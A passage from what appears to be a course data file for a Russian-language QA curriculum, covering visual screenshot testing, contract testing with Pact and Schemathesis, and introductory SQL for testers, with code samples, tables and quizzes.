                  text: 'Маска — не единственный приём. Анимации, мигающий курсор, скроллбары и подгружаемые шрифты дают ложные различия. `animations=\'disabled\'` останавливает CSS-анимации и переходы, `caret=\'hide\'` убирает курсор, а `style_path` позволяет подключить CSS, который скрывает динамические блоки и фиксирует размеры.',
                },
                {
                  type: 'code',
                  caption: 'CSS для стабильности и допуск по доле пикселей',
                  lang: 'python',
                  code: '# freeze.css: * { animation: none !important; transition: none !important; }\n#            .timestamp, .ad-banner { visibility: hidden !important; }\n\nexpect(page.get_by_test_id(\'checkout-form\')).to_have_screenshot(\n    style_path=\'tests/visual/freeze.css\',\n    mask=[page.get_by_test_id(\'total\')],\n    max_diff_pixel_ratio=0.01,\n)\n\npage.evaluate(\'() => document.fonts.ready.then(() => true)\')  # шрифты догружены',
                },
                {
                  type: 'list',
                  items: [
                    'фиксируйте viewport и deviceScaleFactor — иначе размеры «поедут»',
                    'снимайте компонент, а не всю страницу: меньше динамики и проще маскировать',
                    'для полной страницы используйте full_page=True, но помните про ленивую загрузку',
                    'scale=\'css\' уменьшает вес эталонов без потери логики сравнения',
                    'данные (цены, даты, имена) фиксируйте через API/фикстуры, а не маскируйте всё подряд',
                  ],
                },
                {
                  type: 'p',
                  text: 'Не маскируйте половину экрана: если под маской скрыта вся содержательная часть, тест проверяет только рамку. Маска оправдана для действительно недетерминированных элементов — счётчик времени, рекламный блок, аватар со случайной картинкой.',
                },
              ],
            },
            {
              id: 'qa-l28-s3',
              title: 'Когда визуальные тесты оправданы',
              type: 'theory',
              blocks: [
                {
                  type: 'table',
                  caption: 'Плюсы и минусы',
                  head: ['Стоит автоматизировать', 'Не стоит'],
                  rows: [
                    ['Ключевые страницы (лендинг, главная)', 'Каждую страницу продукта'],
                    ['Компоненты дизайн-системы (кнопки, карточки)', 'Динамический контент (лента, чат)'],
                    ['Состояния ошибок (404, 500)', 'Страницы с персонализацией'],
                    ['Тёмная тема', 'Страницы с рекламой, видео'],
                  ],
                },
                {
                  type: 'list',
                  items: [
                    'Визуальные тесты — самые хрупкие в наборе. Один лишний сдвиг — десятки ложных падений',
                    'Всегда снимайте компонент, а не всю страницу: проще маскировать, стабильнее',
                    'В CI зафиксируйте viewport, ОС, браузер — иначе эталоны придётся держать для каждой комбинации',
                    'НЕ заменяет функциональные тесты: кнопка визуально на месте, но может не нажиматься',
                  ],
                },
                {
                  type: 'note',
                  text: 'Визуальные тесты — это про регрессии вёрстки, а не про функциональность. У вас должно быть 3–5 визуальных тестов на ключевые страницы и всё. Больше — превратится в «перезаписываю эталоны каждый релиз».',
                },
                {
                  type: 'p',
                  text: 'Визуальный тест — это не «снял и забыл», а процесс ревью эталонов. Когда diff появляется в PR, его смотрят как код: если изменение ожидаемое (новый дизайн) — эталон обновляют осознанно и коммитят; если нет — это баг вёрстки. Автоматическое обновление эталонов «чтобы CI был зелёным» убивает смысл проверки.',
                },
                {
                  type: 'mermaid',
                  caption: 'Цикл работы с эталоном',
                  code: 'graph LR\n  CHANGE[Изменение вёрстки] --> RUN[Прогон visual-тестов]\n  RUN --> DIFF{Есть diff?}\n  DIFF -->|Нет| OK[Зелёный]\n  DIFF -->|Да| REVIEW[Ревью actual/expected/diff]\n  REVIEW -->|Ожидаемо| UPDATE[Обновить эталон и закоммитить]\n  REVIEW -->|Баг| FIX[Починить вёрстку]',
                },
                {
                  type: 'table',
                  caption: 'Когда визуальные тесты дают отдачу',
                  head: ['Стоит', 'Не стоит'],
                  rows: [
                    ['дизайн-система и компоненты', 'лента с бесконечной подгрузкой'],
                    ['ключевые страницы и состояния ошибок', 'персонализированные страницы'],
                    ['тёмная тема и адаптив на 2–3 ширинах', 'каждая страница на каждом устройстве'],
                    ['проверка после рефакторинга CSS', 'замена функциональных проверок'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Семантическая альтернатива части визуальных проверок — `to_match_aria_snapshot`: снимок ARIA-дерева устойчив к цветам и отступам, но ловит пропавшие роли, подписи и структуру. Разумная комбинация: aria-снимки для доступности и структуры, пиксельные скриншоты — для 3–5 ключевых экранов. Порог различий подбирайте по реальным изменениям: слишком строгий даёт шум на антиалиасинге, слишком мягкий пропускает сдвиг на пару пикселей.',
                },
              ],
            },
            {
              id: 'qa-l28-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Что нужно сделать, чтобы визуальные тесты не были шумными?',
                options: [
                  { id: 'a', text: 'Снимать компонент, а не всю страницу целиком' },
                  { id: 'b', text: 'Маскировать динамические элементы (цены, даты, имена)' },
                  { id: 'c', text: 'Снимать каждый тест в разных браузерах для надёжности' },
                  { id: 'd', text: 'Использовать max_diff_pixels для допуска антиалиасинга' },
                ],
                correct: ['a', 'b', 'd'],
                explanation:
                  'Снимать компонент, маскировать динамику и допускать небольшой diff — три главных приёма против шума. А вот «разные браузеры» — наоборот, увеличивают число эталонов и ложных падений.',
              },
            },
            {
              id: 'qa-l28-s5',
              title: 'Проверь себя: параметры скриншота',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте параметр и его назначение',
                pairs: [
                  { left: 'mask=[...]', right: 'Закрасить динамические элементы' },
                  { left: 'max_diff_pixels=100', right: 'Допуск по числу различающихся пикселей' },
                  { left: 'animations="disabled"', right: 'Отключить анимации на время скриншота' },
                  { left: '--update-snapshots', right: 'Перезаписать эталонные скриншоты' },
                ],
                explanation:
                  'mask — маскирует динамику. max_diff_pixels — допускает антиалиасинг. animations — убирает движение. --update-snapshots — перезаписывает эталоны после осознанного изменения вёрстки.',
              },
            },
          ],
        },
        {
          id: 'qa-l28b',
          title: 'Контрактное тестирование (Pact и OpenAPI)',
          minutes: 30,
          steps: [
            {
              id: 'qa-l28b-s1',
              title: 'Зачем нужно контрактное тестирование между микросервисами',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Представьте классическую ситуацию: команда бэкенда переименовала поле `user_name` в `full_name` в ответе `/api/profile`. Unit-тесты бэкенда зелёные, моки фронтенда тоже зелёные, но на продакшене личный кабинет падает с белым экраном. Интеграционные E2E-тесты со всеми поднятыми сервисами долгие и дорогие. **Контрактное тестирование** решает эту проблему быстро и изолированно.',
                },
                {
                  type: 'mermaid',
                  caption: 'Consumer-Driven Contract Testing (Pact): клиент фиксирует ожидания, сервер их проверяет',
                  code: 'graph LR\n  Consumer["Consumer (Frontend / API-клиент)"] -->|"1. Генерирует контракт<br/>(pact.json)"| Broker[("Pact Broker / Git")]\n  Broker -->|"2. Provider скачивает<br/>ожидания клиентов"| Provider["Provider (Backend API)"]\n  Provider -->|"3. Прогоняет проверку<br/>на своём CI"| Result{"Контракт<br/>соблюдён?"}\n  Result -->|"Нет"| Block["Блокируем деплой<br/>бэкенда!"]',
                },
                {
                  type: 'table',
                  caption: 'Два подхода к контрактному тестированию',
                  head: ['Подход', 'Источник правды', 'Инструменты', 'Когда применять'],
                  rows: [
                    ['Consumer-Driven (CDC)', 'Ожидания потребителей (фронтенд или соседний микросервис) в виде JSON-контракта', 'Pact (`pact-python`)', 'Когда у API много внутренних потребителей и важно не сломать ни одного из них'],
                    ['Provider-Driven (Schema-first)', 'Единая спецификация OpenAPI / Swagger или Protobuf-схема', 'Schemathesis, openapi-core', 'Публичные REST/gRPC API со строгой документацией'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Интеграционные E2E-тесты растут комбинаторно: 5 сервисов, у каждого несколько потребителей — и число связок быстро становится необозримым. Контрактный тест проверяет одну связку изолированно: потребитель фиксирует, что ему нужно, поставщик подтверждает, что это выполняет. Стоимость — секунды вместо поднятия всего стека.',
                },
                {
                  type: 'table',
                  caption: 'Три уровня проверки совместимости',
                  head: ['Подход', 'Что проверяет', 'Скорость', 'Слепота'],
                  rows: [
                    ['unit', 'логику внутри сервиса', 'мс', 'стыки с другими сервисами'],
                    ['contract', 'форму запроса/ответа', 'секунды', 'бизнес-логику и UI'],
                    ['E2E', 'весь сценарий', 'минуты', 'причину без трассировки'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Ключевая идея CDC: контракт принадлежит потребителю, а не поставщику. Поставщик не может «просто переименовать поле» — его CI упадёт на проверке контрактов всех потребителей. Это сдвигает обнаружение несовместимости влево, к моменту коммита, а не к проду или ночному E2E.',
                },
                {
                  type: 'p',
                  text: 'Контрактные тесты не заменяют E2E и не проверяют бизнес-правила. Они отвечают на узкий вопрос: «если потребитель отправит такой запрос, получит ли он ответ ожидаемой формы?». Если сервис один и потребитель один — CDC может быть избыточен, достаточно валидации по OpenAPI. Отдельная ценность — обнаружение дрейфа контракта: поле стало nullable, изменился enum, поменялся тип идентификатора. Unit-тесты поставщика при этом остаются зелёными, а потребитель ломается. CDC фиксирует это на этапе коммита, а Pact Broker хранит историю версий и матрицу совместимости.',
                },
              ],
            },
            {
              id: 'qa-l28b-s2',
              title: 'Consumer-Driven Contracts на Python с Pact',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'В подходе **Consumer-Driven Contracts (Pact)** тест потребителя запускает локальный mock-сервер Pact, описывает, какой запрос он отправит и какую структуру ответа ждёт (важны **типы полей**, а не конкретные значения), а на выходе получает файл контракта `consumer-provider.json`.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Тест потребителя (Consumer) с использованием Pact Matchers',
                  code: 'from pact import Consumer, Provider, Like, Term\n\npact = Consumer("WebFrontend").has_pact_with(Provider("UserService"))\n\ndef test_get_user_contract():\n    # Описываем контракт: нам важны типы полей (Like), а не точное имя "Anna"\n    expected_body = {\n        "id": Like(1),\n        "email": Term(r"^.+@.+\\..+$", "anna@example.com"),\n        "is_active": Like(True),\n    }\n\n    (pact\n     .given("Пользователь с id=1 существует")\n     .upon_receiving("Запрос профиля пользователя 1")\n     .with_request("GET", "/api/users/1")\n     .will_respond_with(200, body=expected_body))\n\n    with pact:\n        result = user_api_client.get_user(1)\n        assert result["id"] == 1\n    # После выхода из блока with сгенерируется файл webfrontend-userservice.json',
                },
                {
                  type: 'note',
                  text: 'Обратите внимание на `Like(1)` и `Term(...)`: контрактный тест НЕ должен проверять бизнес-логику («у Анны баланс 500 рублей»). Он проверяет **форму контракта**: что поле `id` существует и имеет целочисленный тип, а `email` соответствует формату почты.',
                },
                {
                  type: 'p',
                  text: 'Pact работает в две стороны. Потребитель запускает тест против локального mock-сервера и генерирует файл контракта. Поставщик в своём CI скачивает контракты из Pact Broker и «проигрывает» их против реального сервиса: для каждого `given(...)` вызывается провайдер-стейт (подготовка данных), затем запрос и сверка ответа по matcher\'ам.',
                },
                {
                  type: 'code',
                  caption: 'Проверка контрактов на стороне поставщика',
                  lang: 'python',
                  code: 'from pact import Verifier\n\nverifier = Verifier(\n    provider=\'UserService\',\n    provider_base_url=\'http://localhost:8000\',\n)\nverifier.verify_pacts(\n    \'pacts/webfrontend-userservice.json\',\n    provider_states_setup_url=\'http://localhost:8000/_pact/state\',\n)',
                },
                {
                  type: 'code',
                  caption: 'Публикация и проверка совместимости перед деплоем',
                  lang: 'bash',
                  code: 'pact-broker publish pacts/ \\\n  --consumer-app-version=$GIT_SHA \\\n  --broker-base-url=$PACT_BROKER_URL \\\n  --broker-token=$PACT_TOKEN\n\npact-broker can-i-deploy \\\n  --pacticipant UserService --version $GIT_SHA \\\n  --to-environment production',
                },
                {
                  type: 'list',
                  items: [
                    'Like(value) — важен тип, а не конкретное значение',
                    'Term(regex, example) — важен формат (email, дата, UUID)',
                    'EachLike(obj) — массив, каждый элемент соответствует шаблону',
                    'provider state — единственный способ подготовить данные для проверки',
                    'can-i-deploy — гейт в пайплайне: несовместимую версию не выпустят',
                    'не фиксируйте в контракте бизнес-значения: только форму и типы',
                  ],
                },
              ],
            },
            {
              id: 'qa-l28b-s3',
              title: 'Property-based тестирование по OpenAPI: Schemathesis',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Если у сервиса есть спецификация `openapi.yaml`, инструмент **Schemathesis** автоматически генерирует сотни валидных и граничных запросов (пустые строки, отрицательные числа, спецсимволы, пропущенные заголовки) на основе схемы и проверяет, что API не падает с `500 Internal Server Error` и отвечает строго по схеме.',
                },
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Автоматический фаззинг API по OpenAPI-схеме через Schemathesis',
                  code: 'pip install schemathesis\n\n# Запустить проверку всех эндпоинтов из openapi.yaml против локального сервера\nschemathesis run http://localhost:8000/openapi.json --checks all',
                },
                {
                  type: 'p',
                  text: 'Schemathesis строит запросы из OpenAPI-схемы через property-based генерацию (Hypothesis): типы, форматы, границы, обязательные поля, комбинации параметров. Это не замена ручным сценариям, а дешёвый способ найти 500-е, несоответствия схеме и падения на граничных значениях без написания сотен кейсов вручную.',
                },
                {
                  type: 'code',
                  caption: 'Прогон с проверками и отчётом для CI',
                  lang: 'bash',
                  code: 'schemathesis run http://localhost:8000/openapi.json \\\n  --checks all \\\n  --header \'Authorization: Bearer $TOKEN\' \\\n  --workers 4 \\\n  --max-examples 50 \\\n  --junit-xml schemathesis.xml',
                },
                {
                  type: 'table',
                  caption: 'Встроенные проверки',
                  head: ['Проверка', 'Что ловит'],
                  rows: [
                    ['not_a_server_error', 'ответы 5xx на валидные запросы'],
                    ['status_code_conformance', 'код не из описанных в спеке'],
                    ['content_type_conformance', 'неверный Content-Type'],
                    ['response_schema_conformance', 'тело не соответствует схеме'],
                    ['negative_data_rejection', 'API принял заведомо невалидные данные'],
                  ],
                },
                {
                  type: 'list',
                  items: [
                    'фиксируйте seed (--hypothesis-seed) для воспроизводимости падений',
                    'исключайте опасные эндпоинты (удаление, платежи) через --exclude',
                    'начните с 20–50 примеров на эндпоинт, затем увеличивайте',
                    'stateful-режим использует links из спеки для связных сценариев',
                    'добавляйте прогон в ночной CI: он хорошо находит редкие граничные баги',
                    'падение Schemathesis — повод завести баг с конкретным curl из отчёта',
                  ],
                },
              ],
            },
            {
              id: 'qa-l28b-s4',
              title: 'Проверь себя: Pact и контрактные тесты',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'В чём главная идея Consumer-Driven Contract Testing (Pact)?',
                options: [
                  { id: 'a', text: 'Поднять в Docker одновременно все 30 микросервисов компании и прогнать UI-тесты' },
                  { id: 'b', text: 'Потребитель (Consumer) фиксирует в контракте нужные ему поля и типы ответа, а поставщик (Provider) проверяет этот контракт в своём CI без запуска потребителя' },
                  { id: 'c', text: 'Заменить все unit-тесты на проверку SQL-запросов' },
                  { id: 'd', text: 'Проверить скорость ответа сервера под нагрузкой 10 000 RPS' },
                ],
                correct: ['b'],
                explanation:
                  'Контрактные тесты позволяют тестировать совместимость сервисов независимо друг от друга: потребитель публикует свои ожидания, а провайдер гарантирует, что не сломает их при рефакторинге.',
              },
            },
            {
              id: 'qa-l28b-s5',
              title: 'Проверь себя: что проверяет контрактный тест',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Какие утверждения о контрактном тестировании (Pact / Schemathesis) верны?',
                options: [
                  { id: 'a', text: 'Контрактный тест проверяет наличие обязательных полей, их типы (Like) и форматы (Term), а не точные бизнес-значения в БД' },
                  { id: 'b', text: 'Schemathesis умеет автоматически генерировать граничные тест-кейсы на основе OpenAPI / Swagger спецификации' },
                  { id: 'c', text: 'Контрактные тесты полностью заменяют E2E-тесты пользовательских сценариев' },
                  { id: 'd', text: 'Если бэкенд удалит поле, которое ожидает фронтенд в Pact-контракте, проверка провайдера упадёт до выкатки в прод' },
                ],
                correct: ['a', 'b', 'd'],
                explanation:
                  'Контрактные тесты страхуют от несовместимых изменений API (a, b, d), но не заменяют сквозную проверку бизнес-логики (E2E) и нагрузочное тестирование.',
              },
            },
          ],
        },
      ],
    },

    // ─────────────────────────────────────────────
    // m4 — SQL для тестировщика (было qa-m9)
    // ─────────────────────────────────────────────
    {
      id: 'qa-a-m4',
      title: 'SQL для тестировщика',
      lessons: [
        {
          id: 'qa-l29',
          title: 'SQL: зачем тестировщику и как устроены данные',
          minutes: 20,
          steps: [
            {
              id: 'qa-l29-s1',
              title: 'Пять ситуаций, где нужен SQL',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Тестировщику SQL нужен не для «разработки», а для проверки. Вот типичные ситуации, где без него не обойтись.' },
                {
                  type: 'list',
                  items: [
                    'Проверить, что заказ через UI реально записался в БД (а не только «показался на экране»).',
                    'Найти пользователей с аномальными данными: дубли email, отрицательный баланс, заказы без позиций.',
                    'Подготовить тестовые данные: 100 пользователей с разными статусами за один запрос.',
                    'Отладить API-тест: увидеть, что именно вернула БД, а не только ответ API.',
                    'Проверить миграцию: после обновления схемы старые данные не побились.',
                  ],
                },
                { type: 'note', text: 'Тестировщик не пишет продакшн-запросы и не оптимизирует БД. Его SQL — SELECT-ориентированный: посмотреть, проверить, найти. UPDATE/INSERT — только на тестовой БД и с осторожностью.' },
                {
                  type: 'h3',
                  text: 'Границы роли: что тестировщик делает в БД, а что нет',
                },
                {
                  type: 'p',
                  text: 'Разделение ответственности простое: тестировщик читает и проверяет, разработчик и DBA меняют. На практике это означает отдельную read-only роль, доступ к реплике или staging-копии и привычку начинать любую проверку с SELECT. Запись допустима только на тестовой БД, где данные — расходный материал, и только в сценарии подготовки.',
                },
                {
                  type: 'code',
                  caption: 'Read-only роль для QA',
                  lang: 'sql',
                  code: '-- отдельный логин, который физически не может изменить данные\nCREATE ROLE qa_readonly LOGIN PASSWORD \'change-me\';\nGRANT CONNECT ON DATABASE shop TO qa_readonly;\nGRANT USAGE ON SCHEMA public TO qa_readonly;\nGRANT SELECT ON ALL TABLES IN SCHEMA public TO qa_readonly;\nALTER DEFAULT PRIVILEGES IN SCHEMA public\n  GRANT SELECT ON TABLES TO qa_readonly;\n\n-- страховка от случайного UPDATE по невнимательности\nREVOKE INSERT, UPDATE, DELETE, TRUNCATE\n  ON ALL TABLES IN SCHEMA public FROM qa_readonly;',
                },
                {
                  type: 'note',
                  text: 'Read-only не решает двух других проблем: PII в выборке и нагрузку на прод. Даже SELECT * по таблице на 50 млн строк в час пик — это инцидент. Поэтому: явные колонки, LIMIT, фильтр по индексированному полю и, если есть возможность, реплика.',
                },
              ],
            },
            {
              id: 'qa-l29-s2',
              title: 'Схема, на которой будем учиться',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Все примеры в модуле — на схеме интернет-магазина. Четыре таблицы, связанные по id.' },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Схема интернет-магазина',
                  code: `users
  id          integer primary key
  email       text
  name        text
  created_at  timestamp

orders
  id          integer primary key
  user_id     integer references users(id)
  status      text      -- new | paid | shipped | cancelled
  total       numeric
  created_at  timestamp

products
  id          integer primary key
  name        text
  category    text
  price       numeric

order_items
  id          integer primary key
  order_id    integer references orders(id)
  product_id  integer references products(id)
  quantity    integer
  price       numeric   -- цена на момент заказа (может отличаться от products.price)`,
                },
                { type: 'p', text: 'Связи: у пользователя много заказов, у заказа много позиций, у позиции — один товар. Такая структура (users → orders → order_items → products) знакома почти всем, кто работал с бизнес-приложениями.' },
                { type: 'note', text: 'Синтаксис примеров — PostgreSQL. В MySQL/MSSQL мелочи отличаются (например, IFNULL vs COALESCE), но принципы одинаковые. SQL учится один раз — дальше меняются нюансы диалекта.' },
                {
                  type: 'h3',
                  text: 'Метаданные: схема, которой нет в документации',
                },
                {
                  type: 'p',
                  text: 'Документация отстаёт от миграций. Актуальная схема — это то, что реально лежит в БД. Стандарт information_schema переносим между СУБД; в PostgreSQL те же сведения доступны через pg_catalog и читаются быстрее. Три запроса закрывают 90% вопросов: какие таблицы есть, какие в них колонки, кто на кого ссылается.',
                },
                {
                  type: 'code',
                  caption: 'Разведка схемы через information_schema',
                  lang: 'sql',
                  code: '-- какие таблицы реально есть в схеме\nSELECT table_name\nFROM information_schema.tables\nWHERE table_schema = \'public\'\nORDER BY table_name;\n\n-- колонки, типы и обязательность\nSELECT column_name, data_type, is_nullable, column_default\nFROM information_schema.columns\nWHERE table_name = \'orders\'\nORDER BY ordinal_position;\n\n-- внешние ключи: кто на кого ссылается\nSELECT\n    tc.table_name,\n    kcu.column_name,\n    ccu.table_name  AS referenced_table,\n    ccu.column_name AS referenced_column\nFROM information_schema.table_constraints tc\nJOIN information_schema.key_column_usage kcu\n  ON kcu.constraint_name = tc.constraint_name\nJOIN information_schema.constraint_column_usage ccu\n  ON ccu.constraint_name = tc.constraint_name\nWHERE tc.constraint_type = \'FOREIGN KEY\';',
                },
                {
                  type: 'note',
                  text: 'Метаданные — первый шаг перед любым запросом: имена колонок, nullable, типы, FK. Это же быстрый способ проверить миграцию: колонка появилась, тип правильный, FK на месте, а не только «деплой прошёл».',
                },
              ],
            },
            {
              id: 'qa-l29-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Что из перечисленного — типичная задача тестировщика в SQL?',
                options: [
                  { id: 'a', text: 'Написать API-эндпоинт для заказов' },
                  { id: 'b', text: 'Проверить, что заказ из UI корректно записался в таблицу orders' },
                  { id: 'c', text: 'Спроектировать новую схему БД для продакшена' },
                  { id: 'd', text: 'Оптимизировать индексы для ускорения отчётов' },
                ],
                correct: ['b'],
                explanation:
                  'Тестировщик использует SQL для проверки данных после действий. Написание эндпоинтов, схем и оптимизация индексов — задачи разработчика и DBA.',
              },
            },
            {
              id: 'qa-l29-s4',
              title: 'Первый SQL-запрос: SELECT',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'SELECT — это «что взять», FROM — «откуда». Звёздочка `*` означает «все колонки». Попробуйте выполнить запрос в песочнице.' },
                {
                  type: 'sandbox',
                  sandbox: {
                    schema: `CREATE TABLE users (id INTEGER, email TEXT, name TEXT);
INSERT INTO users VALUES
  (1, 'anna@x.com', 'Анна'),
  (2, 'boris@x.com', 'Борис'),
  (3, 'vera@x.com', 'Вера');`,
                    task: 'Выведите `id` и `email` всех пользователей. Отсортируйте по `id`.',
                    solution: 'SELECT id, email FROM users ORDER BY id;',
                    expected: {
                      columns: ['id', 'email'],
                      rows: [
                        [1, 'anna@x.com'],
                        [2, 'boris@x.com'],
                        [3, 'vera@x.com'],
                      ],
                      order: 'order',
                    },
                    hint: 'SELECT id, email FROM users ORDER BY id',
                  },
                },
                { type: 'note', text: 'Без ORDER BY порядок строк не гарантирован — СУБД может вернуть «в любом». Если тест полагается на порядок — всегда сортируйте.' },
                {
                  type: 'p',
                  text: 'Проверка запросом — это всегда тройка: действие, запрос, ожидание. Действие создаёт состояние (POST /orders), запрос его читает, ожидание формулируется конкретными значениями, а не «выглядит нормально». Без третьего элемента запрос — это просто просмотр.',
                },
                {
                  type: 'code',
                  caption: 'Каркас проверки после действия',
                  lang: 'sql',
                  code: '-- 1. действие: POST /orders {product_id: 7, qty: 2} -> id = 12345\n-- 2. запрос:\nSELECT id, user_id, status, total, created_at\nFROM orders\nWHERE id = 12345;\n\n-- 3. ожидание:\n--    ровно одна строка;\n--    status = \'new\';\n--    user_id = 42 (владелец токена);\n--    total = 2 * цена товара 7 на момент заказа.',
                },
                {
                  type: 'note',
                  text: 'SELECT безопасен для состояния, но не для нагрузки: на проде проверяйте по ключу (WHERE id = ...), а не по всей таблице, и держите statement_timeout — иначе зависший запрос тестировщика станет инцидентом.',
                },
                {
                  type: 'p',
                  text: 'Ещё один нюанс: BETWEEN с timestamp включает полночь следующего дня — классический off-by-one в проверках периодов. Для интервалов используйте полуоткрытый вариант: created_at >= \'2025-01-01\' AND created_at < \'2025-02-01\'.',
                },
              ],
            },
            {
              id: 'qa-l29-s5',
              title: 'Проверь себя: таблицы и связи',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте таблицу и что в ней хранится',
                pairs: [
                  { left: 'users', right: 'Пользователи: email, имя, дата регистрации' },
                  { left: 'orders', right: 'Заказы: статус, сумма, дата' },
                  { left: 'order_items', right: 'Позиции заказа: товар и количество' },
                  { left: 'products', right: 'Каталог товаров: название, цена' },
                ],
                explanation:
                  'users → orders → order_items → products — связи «один ко многим». Понимание схемы — половина навыка SQL: прежде чем писать запрос, надо знать, где какие данные.',
              },
            },
          ],
        },
        {
          id: 'qa-l30',
          title: 'SELECT и WHERE: базовая выборка',
          minutes: 25,
          steps: [
            {
              id: 'qa-l30-s1',
              title: 'Что вернуть и откуда',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'SELECT — это «что взять», FROM — «откуда взять», WHERE — «какие строки подходят». Порядок в запросе именно такой, хотя логически сначала фильтруются строки, а потом выбираются колонки.' },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Простейший SELECT',
                  code: `-- Все колонки, все строки (осторожно: на большой таблице — долго)
SELECT * FROM users;

-- Конкретные колонки
SELECT id, email FROM users;

-- С псевдонимом
SELECT email AS contact FROM users;

-- Фильтрация
SELECT id, email FROM users WHERE name = 'Анна';

-- Несколько условий: AND / OR
SELECT * FROM orders
WHERE status = 'paid' AND total > 1000;

SELECT * FROM orders
WHERE status = 'paid' OR status = 'shipped';`,
                },
                { type: 'note', text: 'SELECT * на большой таблице — антипаттерн. Он тянет все колонки, включая blob/text, и ломается, когда в таблицу добавили новую колонку. Для тестов и проверок лучше явно перечислять нужные поля.' },
                {
                  type: 'h3',
                  text: 'Проверка — это сравнение, а не «посмотреть глазами»',
                },
                {
                  type: 'p',
                  text: 'Ручной просмотр не ловит регрессии и не масштабируется. Запрос в автотесте — контракт: явные колонки, выборка по ключу, детерминированный порядок. Если запрос вернул None или другое значение, тест падает с понятным сообщением, а не «пойду гляну в psql». Сравнивать нужно и число строк: ноль строк — это тоже результат, и часто именно он означает баг.',
                },
                {
                  type: 'code',
                  caption: 'Проверка записи в БД из pytest',
                  lang: 'python',
                  code: 'PRODUCT_PRICE = 1490\n\ndef test_order_created(db, api):\n    created = api.post("/orders", json={"product_id": 7, "qty": 2}).json()\n\n    with db.cursor() as cur:\n        cur.execute(\n            "SELECT user_id, status, total FROM orders WHERE id = %s",\n            (created["id"],),\n        )\n        row = cur.fetchone()\n\n    assert row is not None, "заказ не записан в БД"\n    user_id, status, total = row\n    assert status == "new"\n    assert total == 2 * PRODUCT_PRICE',
                },
                {
                  type: 'note',
                  text: 'Явный список колонок в SELECT — не только стиль. Если в таблицу добавили поле, SELECT * в тесте продолжит работать, но проверять новое поле не начнёт, а миграция с удалением колонки сломает весь тест.',
                },
              ],
            },
            {
              id: 'qa-l30-s2',
              title: 'Операторы WHERE: полный арсенал',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Основные операторы',
                  code: `-- Сравнения
WHERE total = 1000
WHERE total != 1000
WHERE total > 500
WHERE total BETWEEN 500 AND 1000    -- включительно с обеих сторон

-- Списки
WHERE status IN ('paid', 'shipped')
WHERE status NOT IN ('cancelled', 'deleted')

-- NULL (ВАЖНО: не работает через =)
WHERE user_id IS NULL
WHERE user_id IS NOT NULL

-- LIKE — поиск по шаблону
WHERE email LIKE '%@gmail.com'      -- заканчивается на
WHERE name LIKE 'Ан%'               -- начинается на «Ан»
WHERE name LIKE '%ова'              -- заканчивается на «ова»
WHERE email LIKE '%@_mail.com'      -- _ — один любой символ

-- Даты
WHERE created_at >= '2025-01-01'
WHERE created_at >= NOW() - INTERVAL '7 days'`,
                },
                { type: 'note', text: 'NULL — это «неизвестно», а не «пустая строка». Любое сравнение с NULL через = даёт NULL (не true и не false), поэтому WHERE user_id = NULL вернёт 0 строк. Используйте IS NULL / IS NOT NULL.' },
                { type: 'p', text: 'Регистр: PostgreSQL и MySQL сравнивают строки с учётом регистра (в большинстве коллаций). Чтобы не зависеть — используйте LOWER() или ILIKE (PostgreSQL):' },
                {
                  type: 'code',
                  lang: 'sql',
                  code: `WHERE LOWER(email) LIKE '%@gmail.com'    -- универсально
WHERE email ILIKE '%@gmail.com'          -- только PostgreSQL`,
                },
                {
                  type: 'h3',
                  text: 'Приоритет AND/OR: классическая ловушка',
                },
                {
                  type: 'code',
                  caption: 'Скобки меняют смысл запроса',
                  lang: 'sql',
                  code: '-- Задумано: отменённые ИЛИ оплаченные за последнюю неделю\nSELECT id, status, created_at\nFROM orders\nWHERE status = \'cancelled\' OR status = \'paid\'\n  AND created_at >= NOW() - INTERVAL \'7 days\';\n-- Фактически: cancelled — за всё время, потому что AND связывает сильнее OR\n\n-- Правильно:\nSELECT id, status, created_at\nFROM orders\nWHERE (status = \'cancelled\' OR status = \'paid\')\n  AND created_at >= NOW() - INTERVAL \'7 days\';',
                },
                {
                  type: 'p',
                  text: 'Второй скрытый слой — индексы. LOWER(email) = \'...\' и LIKE \'%@gmail.com\' не используют обычный btree-индекс: на staging с тысячей строк это незаметно, на проде превращается в Seq Scan по миллионам. Проверка плана запроса через EXPLAIN на реальном объёме — часть проверки самого запроса.',
                },
                {
                  type: 'note',
                  text: 'Даты сравнивайте явно: created_at >= \'2025-01-01\' — это полночь в таймзоне сессии, а не UTC. В тестах фиксируйте timezone и передавайте timestamp с зоной, иначе проверка пройдёт на ноутбуке и упадёт в CI. И отдельно смотрите EXPLAIN: Seq Scan там, где ожидался Index Scan, — это либо баг запроса, либо устаревшая статистика.',
                },
              ],
            },
            {
              id: 'qa-l30-s3',
              title: 'ORDER BY, LIMIT, DISTINCT',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Сортировка и ограничение',
                  code: `-- Сортировка по возрастанию (по умолчанию)
SELECT * FROM orders ORDER BY created_at;

-- По убыванию
SELECT * FROM orders ORDER BY created_at DESC;

-- По нескольким полям: сначала статус, потом дата
SELECT * FROM orders ORDER BY status, created_at DESC;

-- Топ-10 последних заказов
SELECT * FROM orders ORDER BY created_at DESC LIMIT 10;

-- Пропустить 20, взять 10 (пагинация)
SELECT * FROM orders ORDER BY id LIMIT 10 OFFSET 20;`,
                },
                {
